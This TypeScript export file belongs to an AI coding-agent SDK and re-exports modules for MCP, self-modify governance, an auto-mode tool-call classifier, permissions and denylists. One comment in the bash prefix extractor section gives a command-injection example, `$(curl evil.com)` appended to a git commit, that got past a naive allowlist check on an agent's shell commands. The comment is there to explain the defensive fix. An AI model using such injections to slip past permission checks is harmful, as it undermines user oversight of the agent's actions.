  RunEvent,
  RunOptions,
  RunResult,
} from '@kodax-ai/agent';

export type { CompactionResult } from '@kodax-ai/agent';
export {
  createAgent,
  createHandoff,
  createInMemorySession,
  DefaultSummaryCompaction,
  Runner,
  registerPresetDispatcher,
} from '@kodax-ai/agent';

// v0.7.42 — agent config home + third-party app namespace helper.
// Re-exported from `@kodax-ai/coding` so SDK consumers reach them via the
// root SDK or `/coding` subpath without depending on `@kodax-ai/agent`
// directly. `getAppDataDir` is the entrypoint downstream SDK embedders
// (KodaX Space, IDE extensions) should use for `~/.kodax/apps/<appId>/`.
export {
  getAgentConfigHome,
  getAgentConfigPath,
  setAgentConfigHome,
  getAppDataDir,
} from '@kodax-ai/agent';

// v0.7.35.1 FEATURE_142 (A-R1): coding-AMA H2 role declarations are
// coding-side now (`@kodax-ai/coding/src/agents/task-engine-agents.ts`),
// re-exported through coding's `agents/` barrel. See ADR-021.
// FEATURE_193 v0.7.43: V1 chain (Scout/Planner/Generator) Agent declarations
// retired. Name constants survive for historical
// session id compat.
export {
  SCOUT_AGENT_NAME,
  PLANNER_AGENT_NAME,
  GENERATOR_AGENT_NAME,
  WORKER_AGENT_NAME,
  TASK_ENGINE_ROLE_AGENTS,
  workerAgent,
} from './agents/task-engine-agents.js';

export { DEFAULT_CODING_AGENT_NAME } from './coding-preset.js';
export { createDefaultCodingAgent } from './default-coding-agent.js';

// FEATURE_085 (v0.7.26): adapter wrapping the legacy per-tool truncation
// policy as a Layer A ToolGuardrail.afterTool. Opt-in — the direct-engine (coding preset) path
// continues to call applyToolResultGuardrail directly.
export {
  TOOL_RESULT_TRUNCATION_GUARDRAIL_NAME,
  createToolResultTruncationGuardrail,
} from './tools/tool-result-truncation-guardrail.js';

// FEATURE_082 (v0.7.24): LineageExtension and LineageCompaction moved to
// `@kodax-ai/agent`. Barrel re-export kept for
// batteries-included consumers; not a deprecation shim.
export type {
  LineageArtifactLedgerPayload,
  LineageEntryType,
  LineageLabelPayload,
  LineageTreeNode,
  LineageCompactionDelegates,
} from '@kodax-ai/agent';

export { LINEAGE_ENTRY_TYPES, LineageExtension, LineageCompaction } from '@kodax-ai/agent';

// NOTE: `KodaXSessionLineage` is exported above (line ~90) alongside the
// legacy session types. As of FEATURE_081 (v0.7.23) it is superseded by
// `Session` + `LineageExtension`; scheduled for removal in FEATURE_086
// (v0.7.27) alongside the `KodaX*` prefix cleanup.
export type {
  ExecOptions,
  ExecResult,
  WebhookOptions,
  WebhookResult,
} from './extensions/helpers.js';

// FEATURE_082 (v0.7.24): MCP provider moved to `@kodax-ai/agent`. Barrel
// re-export kept for batteries-included consumers; not a deprecation shim.
export type {
  McpServerConfig,
  McpServersConfig,
  McpTransportKind,
  McpConnectMode,
  McpCapabilityKind,
  McpCapabilityRisk,
  McpIcon,
  McpToolTaskSupport,
  McpCatalogItem,
  McpCapabilityDescriptor,
  McpServerCatalogSnapshot,
  McpServerRuntimeDiagnostics,
  McpProviderOptions,
  McpReverseCapabilities,
  McpRoot,
  McpElicitRequest,
  McpElicitResult,
  McpSamplingRequest,
  McpSamplingResult,
  McpTransport,
  McpTransportEvents,
  ProtectedResourceMetadata,
  AuthorizationServerMetadata,
  DiscoveredOAuthEndpoints,
  WwwAuthenticateChallenge,
  OAuthLoginConsent,
  PerformOAuthLoginOptions,
  OAuthClientInfo,
  McpServerStatus,
  McpServerLogs,
  McpServerToolList,
  McpServerCatalog,
} from '@kodax-ai/agent';
export {
  McpCapabilityProvider,
  McpServerRuntime,
  createMcpTransport,
  McpAuthRequiredError,
  McpExpiredSessionError,
  defaultMcpCacheDir,
  createMcpCapabilityId,
  normalizeMcpCapabilityId,
  parseMcpCapabilityId,
  searchMcpCatalog,
  getMcpCachePaths,
  buildInitializeCapabilities,
  discoverOAuthEndpoints,
  discoverProtectedResourceMetadata,
  discoverAuthorizationServerMetadata,
  extractResourceMetadataUrl,
  extractInsufficientScope,
  performOAuthLogin,
  loadValidToken,
  registerOAuthClient,
  McpManager,
  createMcpManager,
} from '@kodax-ai/agent';

// FEATURE_087 + FEATURE_088 (v0.7.28): Construction Runtime — runtime-
// generated tools / agents / skills. v0.7.28 ships tool generation only.
export type {
  ConstructionArtifact,
  ArtifactStatus,
  Capabilities,
  ConstructionPolicy,
  ConstructionPolicyVerdict,
  ScriptSource,
  StagedHandle,
  TestResult,
  ToolContent,
  LoadHandlerOptions,
  LoadHandlerScope,
  CreateCtxProxyOptions,
  // Phase 2 static-check pipeline
  AstCheckResult,
  AstRuleId,
  AstRuleViolation,
  SchemaProvider,
  SchemaValidationResult,
  BuildPromptInput,
  LlmReviewClient,
  LlmReviewResult,
  LlmReviewVerdict,
  TestArtifactOptions,
  // FEATURE_090 (v0.7.32): self-modify governance types — surface
  // consumed by the `kodax constructed *` CLI commands (P5/P6) and
  // the REPL self-modify bootstrap. `AgentContent` stays
  // package-private — it's a manifest internal, not a CLI/REPL-facing
  // shape; if a downstream consumer ever needs it we add it back then.
  AgentArtifact,
  KodaXAgentScope,
  AuditEntry,
  AuditEventKind,
  BudgetState,
  DisableState,
  RollbackResult,
  SelfModifyAskUser,
  SelfModifyAskUserInput,
  SelfModifyDiffSummary,
  SelfModifyDiffSeverity,
} from './construction/index.js';

export {
  listCodingDispatchableAgents,
  resolveCodingDispatchableAgent,
} from './external-agents/local-catalog.js';
export type { CodingDispatchableAgentRoute } from './external-agents/local-catalog.js';

export {
  CapabilityDeniedError,
  ConstructionManifestError,
  DEFAULT_HANDLER_TIMEOUT_MS,
  defaultPolicy,
  configureRuntime,
  stage,
  testArtifact,
  activate,
  revoke,
  listArtifacts,
  readArtifact,
  rehydrateActiveArtifacts,
  listConstructed,
  findByVersion,
  listAll,
  loadHandler,
  createCtxProxy,
  // Phase 2 static-check pipeline
  runAstRules,
  validateToolSchemaForProvider,
  buildLlmReviewPrompt,
  parseLlmReviewVerdict,
  runLlmReview,
  // FEATURE_090 (v0.7.32): self-modify governance — audit log,
  // budget counter, deferred resolver swap. CLI surface and REPL
  // bootstrap consume these.
  appendAuditEntry,
  readAuditEntries,
  DEFAULT_SELF_MODIFY_BUDGET,
  readBudget,
  resetBudget,
  remainingSelfModifyBudget,
  disableSelfModify,
  readDisableState,
  rollbackSelfModify,
  drainPendingSwaps,
  hasPendingSwap,
  resolveConstructedAgent,
  REPO_EXPLORER_AGENT_NAME,
  REPO_EXPLORER_TOOL_NAMES,
  ensureBuiltinRepoExplorerAgent,
  // FEATURE_191 (v0.7.43) — markdown-defined agent loader. REPL bootstrap
  // calls `loadAgentsFromMarkdown` after `rehydrateActiveArtifacts` so
  // `.kodax/agents/*.md` agents register alongside on-disk artifacts.
  loadAgentsFromMarkdown,
  // FEATURE_197 (v0.7.43) — read-only discovery API for SDK consumers
  // (e.g. agent-picker UIs) that need to list markdown agents without
  // triggering admission/registration side effects.
  discoverMarkdownAgents,
  loadMarkdownAgentScope,
  // Test-only — reset module-singleton state between hermetic test runs.
  _resetRuntimeForTesting,
} from './construction/index.js';
// FEATURE_191 + FEATURE_197 — type exports for the markdown loader +
// discovery surfaces (consumed by REPL `BootstrapConstructionRuntimeResult`
// + SDK embedders building agent-picker UIs).
export type {
  LoadAgentsFromMarkdownOptions,
  LoadAgentsFromMarkdownResult,
  LoadMarkdownAgentScopeOptions,
  LoadMarkdownAgentScopeResult,
  MarkdownLoadFailure,
  MarkdownAgentLoadWarning,
  MarkdownAgentToolFilter,
  LoadedMarkdownAgent,
  DiscoveredMarkdownAgent,
  DiscoverMarkdownAgentsResult,
} from './construction/index.js';

// ============== FEATURE_092 (v0.7.33): Auto-Mode Classifier ==============
//
// Public surface for the auto-mode tool-call classifier. Phase 2b.7b/2b.8
// is consumed by Auto host-boundary review; the eval suite consumes the same
// surface to measure reviewer quality.
export {
  classify,
  CLASSIFIER_MAX_OUTPUT_TOKENS,
  DEFAULT_CLASSIFIER_TIMEOUT_MS,
  DEFAULT_CLASSIFIER_RETRY_TIMEOUT_MS,
} from './guardrails/auto-mode/classify.js';
export type {
  ClassifyOptions,
  ClassifyDecision,
  ClassifierAttemptDiagnostics,
  ClassifierAttemptOutcome,
  ClassifierFailureKind,
} from './guardrails/auto-mode/classify.js';
export * from './guardrails/auto-mode/permission-analyzer.js';
export * from './permissions/permission.js';
/** Resolves a file-tool `path` exactly as the file tools do, including `~` and temp aliases. */
export { resolveExecutionPath as resolveToolTargetPath } from './runtime-paths.js';
export * from './permissions/agent-home-policy.js';
export * from './permissions/bash-ast.js';
export * from './permissions/exec-policy.js';
export * from './permissions/powershell-mutation.js';
export * from './permissions/shell-command-sets.js';
export { buildClassifierPrompt } from './guardrails/auto-mode/classifier-prompt.js';
export type {
  BuildClassifierPromptInput,
  ClassifierPrompt,
} from './guardrails/auto-mode/classifier-prompt.js';
export { stripAssistantText } from './guardrails/auto-mode/transcript-strip.js';
export type { StripOptions } from './guardrails/auto-mode/transcript-strip.js';
export { parseClassifierOutput } from './guardrails/auto-mode/parse-output.js';
export type {
  ClassifierDecision,
  ClassifierHazard,
  ClassifierObservedProtocol,
  ClassifierOutputWarningCode,
  ClassifierParseFailureCode,
  ClassifierProtocol,
} from './guardrails/auto-mode/parse-output.js';
// Auto-mode denial counter (recent-window + consecutive block tally) — distinct
// from the FEATURE_044/045 input-signature `DenialTracker` exported above.
export {
  createDenialTracker as createAutoModeDenialTracker,
  recordBlock as recordAutoModeBlock,
  recordAllow as recordAutoModeAllow,
  shouldFallback as autoModeDenialShouldFallback,
  CONSECUTIVE_THRESHOLD as AUTO_MODE_DENIAL_CONSECUTIVE_THRESHOLD,
  RECENT_DENIAL_THRESHOLD as AUTO_MODE_RECENT_DENIAL_THRESHOLD,
  RECENT_WINDOW_SIZE as AUTO_MODE_DENIAL_WINDOW_SIZE,
} from './guardrails/auto-mode/denial-tracker.js';
export type { DenialTracker as AutoModeDenialTracker } from './guardrails/auto-mode/denial-tracker.js';
export {
  createCircuitBreaker,
  recordError as recordBreakerError,
  shouldFallback as breakerShouldFallback,
  ERROR_THRESHOLD as BREAKER_ERROR_THRESHOLD,
  WINDOW_MS as BREAKER_WINDOW_MS,
} from './guardrails/auto-mode/circuit-breaker.js';
export type { CircuitBreaker } from './guardrails/auto-mode/circuit-breaker.js';
export {
  parseModelSpec,
  resolveClassifierModel,
} from './guardrails/auto-mode/model-resolver.js';
export type {
  ParsedModelSpec,
  ResolveSource,
  ResolveClassifierModelOptions,
  ResolvedClassifierModel,
} from './guardrails/auto-mode/model-resolver.js';
export {
  createAutoModeToolGuardrail,
} from './guardrails/auto-mode/guardrail.js';
export type {
  AutoModeSharedState,
  AutoModeGuardrailConfig,
  AutoModeToolGuardrail,
  AutoModeAskUser,
  AutoModeAskUserVerdict,
  AutoModeDecisionDiagnostics,
  AutoModeRulesContext,
  AutoModeRulesDecision,
  AutoModeRulesEvaluator,
  AutoModePermissionBoundary,
  AutoModePermissionTarget,
  AutoModePermissionOperation,
  AutoModePermissionReview,
  AutoModeCallAnalyzer,
  AutoModeStats,
} from './guardrails/auto-mode/guardrail.js';

// FEATURE_158 (v0.7.39): signal collector contract for the auto-mode
// classifier prompt + UI Scope/Risk rendering. REPL injects path-aware
// bash collector via `extraCollectors` (see `extraCollectors` on
// AutoModeGuardrailConfig).
export {
  collectAllSignals,
  type SignalCollector,
  type ToolCallSignal,
} from './guardrails/auto-mode/signals.js';
export { bashSignalCollector } from './guardrails/auto-mode/bash-signals.js';
export { fileSignalCollector } from './guardrails/auto-mode/file-signals.js';
export {
  checkAbsoluteDeny,
  detectCatastrophicShellCommand,
  type AbsoluteDenyCheck,
  type AbsoluteDenyResult,
  type AbsoluteDenyMatch,
  type AbsoluteDenyMiss,
  type TierZeroPatternId,
} from './guardrails/auto-mode/absolute-denylist.js';
// ============== FEATURE_153 (v0.7.38): Bash Command Prefix Extractor ==============
//
// LLM-backed prefix extraction for bash allowlist matching, replacing the
// pre-FEATURE_153 naive `command.startsWith(pattern)` check that was vulnerable
// to command injection (`git commit -m "x" $(curl evil.com)` matched a
// `Bash(git commit:*)` allowlist pattern). Extractor + LRU-cached factory live
// in this module so the auto-mode classifier and the prefix extractor share
// the same `sideQuery` / cost-tracker / abort plumbing.
export {
  BASH_POLICY_SPEC,
  extractCommandPrefix,
  createBashPrefixExtractor,
} from './guardrails/auto-mode/bash-prefix-extractor.js';
export type {
  BashPrefixResult,
  ExtractCommandPrefixOptions,
  BashPrefixExtractor,
  CreateBashPrefixExtractorOptions,
} from './guardrails/auto-mode/bash-prefix-extractor.js';

// ============== FEATURE_192 v0.7.44 — /goal Persistent Goal ==============
export {
  BLOCKER_REQUIRED_CONSECUTIVE_TURNS,
  applyAccountingDelta,
  buildBlockedGoal,
  buildCompleteGoal,
  buildCreatedGoal,
  buildGoalRuntimeBinding,
  buildSessionGoalRuntimeBinding,
  buildPausedGoal,
  buildResumedGoal,
  chargeGoalTokens,
  goalTokenDelta,
  isValidTokenBudget,
  makeDisabledGoalToolsContext,
  recordBlockerAttempt,
  resetBlockerCounter,
  shouldFlipBudgetLimited,
  turnWallTimeDelta,
  withGoalBeforeNextTurn,
  withGoalStopHook,
  planGoalCreate,
  planGoalTransition,
} from './goal/index.js';
export type { GoalPlan } from './goal/index.js';
export type {
  BlockerAttemptResult,
  GoalBlockedResult,
  GoalCompleteResult,
  GoalCreateInput,
  GoalLifecycleContext,
  GoalRuntimeBinding,
  GoalRuntimeBindingDeps,
  GoalToolsContext,
} from './goal/index.js';

// FEATURE_209 (v0.7.45): tracing activation in production.
export { bootstrapTracing, TRACING_ENV } from './runtime/tracing-bootstrap.js';
export type { BootstrapTracingOptions } from './runtime/tracing-bootstrap.js';

// FEATURE_218 (v0.7.47): self-knowledge manual — resolver reused by the
// kodax_manual tool and the REPL `/help <topic>` path.
export { resolveKodaXManual } from './self-knowledge/resolver.js';
// FEATURE_221: MANUAL_REGISTRY lets an SDK consumer read the base topic bodies
// at build time (to write accurate product docs / decide what to keep);
// KODAX_UNDERLYING_CAPABILITY_TOPICS is the recommended subset a white-label
// consumer keeps when replacing the manual (selfManual.baseTopics).
export {
  MANUAL_TOPIC_IDS,
  MANUAL_REGISTRY,
  KODAX_UNDERLYING_CAPABILITY_TOPICS,
} from './self-knowledge/registry.js';
export {
  SELF_KNOWLEDGE_ROUTING_RULE,
  buildSelfKnowledgeRoutingRule,
} from './self-knowledge/routing-rule.js';
// FEATURE_221: the productName-parameterized kodax_manual tool description
// (white-label). Sibling to buildSelfKnowledgeRoutingRule.
export {
  buildManualToolDescription,
  withManualToolBranding,
} from './self-knowledge/tool-description.js';
export type {
  KodaXManualTopicId,
  KodaXManualIndexTopic,
  KodaXManualTopicInput,
  // FEATURE_221: KodaXManualTopic / KodaXManualSource are the value types of the
  // newly-exported MANUAL_REGISTRY, so a consumer reading base topics can name them.
  KodaXManualTopic,
  KodaXManualSource,
  ResolveKodaXManualInput,
  ResolveKodaXManualOptions,
  ResolveKodaXManualResult,
} from './self-knowledge/types.js';

// FEATURE_132 (v0.7.47): native LSP integration — edit-time diagnostics
// reflux. Hosts inject/own a service via `options.context.lspService` and
// call `shutdownAll()` on teardown; default is the process-wide singleton.
export {
  LspService,
  getDefaultLspService,
  shutdownDefaultLspService,
  languageIdForPath,
  report as reportLspDiagnostics,
  LSP_SERVERS,
} from './lsp/index.js';
export type {
  LspServerInfo,
  DiagnosticsRequest,
  LspServiceConfig,
} from './lsp/index.js';

// FEATURE_217 (v0.7.49) — Dynamic Workflow Harness: agent backend +
// built-in workflows + run-graph + headless orchestrator.
export * from './workflows/index.js';
export {
  CodingActorSession,
  actorQueueId,
  createExternalActorTurnExecutor,
  createLocalCodingActorControl,
} from './agent-runtime/actor-runtime.js';
export type { CodingActorSessionOptions, CodingActorCredentialAccessFactory, CodingActorEnvironmentFactory } from './agent-runtime/actor-runtime.js';
export { SessionBackgroundShells, backgroundShellEndNotice, monitorLinesNotice } from './tools/background-shells.js';
export type { BackgroundShell, BackgroundShellEnd, MonitorLines } from './tools/background-shells.js';
export type { KodaXSessionScheduleInfo, KodaXSessionSchedules } from './tools/schedules.js';
export type { KodaXSessionMessages, KodaXSessionPeer } from './tools/sessions.js';
export { resolveSkillModelOverride } from './skill-invocation-policy.js';
export { KodaXSkillInvocationError, type KodaXSkillInvocationErrorCode } from './skill-invocation-error.js';
export { createSessionVisualObservationOwner } from './media/visual-owner.js';
